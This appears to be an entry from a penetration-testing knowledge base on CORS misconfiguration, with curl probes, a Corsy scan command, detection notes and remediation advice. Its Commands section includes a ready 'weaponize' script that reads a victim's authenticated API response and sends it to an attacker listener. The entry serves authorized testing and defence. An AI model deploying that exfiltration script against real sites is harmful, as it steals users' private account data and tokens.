---
id: WEB-CORS
title: "CORS Misconfiguration"
category: web-application
attack: ["T1190"]
platforms: ["web"]
tags: ["cors", "acao", "cross-origin", "data-theft"]
tools: ["corsy", "curl", "burpsuite"]
risk: medium
---
# CORS Misconfiguration

> **ATT&CK:** T1190 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** medium

## Overview

Cross-Origin Resource Sharing misconfigurations let a malicious website read authenticated responses from a victim's active session with the target. The dangerous pattern is reflecting an arbitrary Origin (or trusting null or weak substring matches) together with Access-Control-Allow-Credentials: true, which lets attacker JavaScript make credentialed requests and read private data such as profile details, API keys, and CSRF tokens. Impact depends on what the credentialed endpoints return.

## Commands

```bash
# Vulnerable if the response echoes Access-Control-Allow-Origin: https://evil.<DOMAIN> together with Access-Control-Allow-Credentials: true.
curl -s -I https://<TARGET>/api/account -H "Origin: https://evil.<DOMAIN>"
# ACAO: null with credentials is exploitable from a sandboxed iframe, which sends Origin: null.
curl -s -I https://<TARGET>/api/account -H "Origin: null"
# Also try https://evil<TARGET> and pre/post-domain variants; weak substring/regex origin checks accept these.
curl -s -I https://<TARGET>/api/account -H "Origin: https://<TARGET>.evil.<DOMAIN>"
# Corsy enumerates endpoints and classifies each flaw (reflected origin, null, pre-domain wildcard, unescaped dot, etc.).
python3 corsy.py -u https://<TARGET> -t 10 --headers "Cookie: session=<COOKIE>"
# Weaponize: host this and lure an authenticated victim; their browser reads the private response and ships it to your listener.
<script>fetch("https://<TARGET>/api/account",{credentials:"include"}).then(r=>r.text()).then(d=>fetch("https://<LHOST>/?d="+encodeURIComponent(d)))</script>
```

## Detection & OPSEC

The data theft executes in the victim's browser, so the target server mostly sees a normal credentialed request carrying an attacker Origin header; review server/WAF access logs for sensitive reads with unexpected Origin/Referer values. Automated scanners (Corsy, CORScanner) are moderately loud, producing bursts of OPTIONS/GET requests with many varied Origin headers that pre-flight logging and WAFs can flag. Delivery relies on luring the victim to a malicious page, so proxy, DNS, and email-gateway telemetry may catch the lure. Defenders can detect the flaw proactively by monitoring for reflected Access-Control-Allow-Origin values and using client-side CSP report-uri.

## Remediation

Do not reflect the Origin header into Access-Control-Allow-Origin. Validate each request's Origin against a strict server-side allow-list of trusted origins and echo only an exact full match (scheme + host + port), never a substring/regex that can be bypassed. Never pair ACAO: * or a reflected origin with Access-Control-Allow-Credentials: true, and never allow the literal null origin. Keep sensitive data off CORS-enabled endpoints where possible, scope credentials narrowly, and treat CORS as an authorization boundary rather than an authentication mechanism.

## References

- https://portswigger.net/web-security/cors
- https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/07-Testing_Cross_Origin_Resource_Sharing

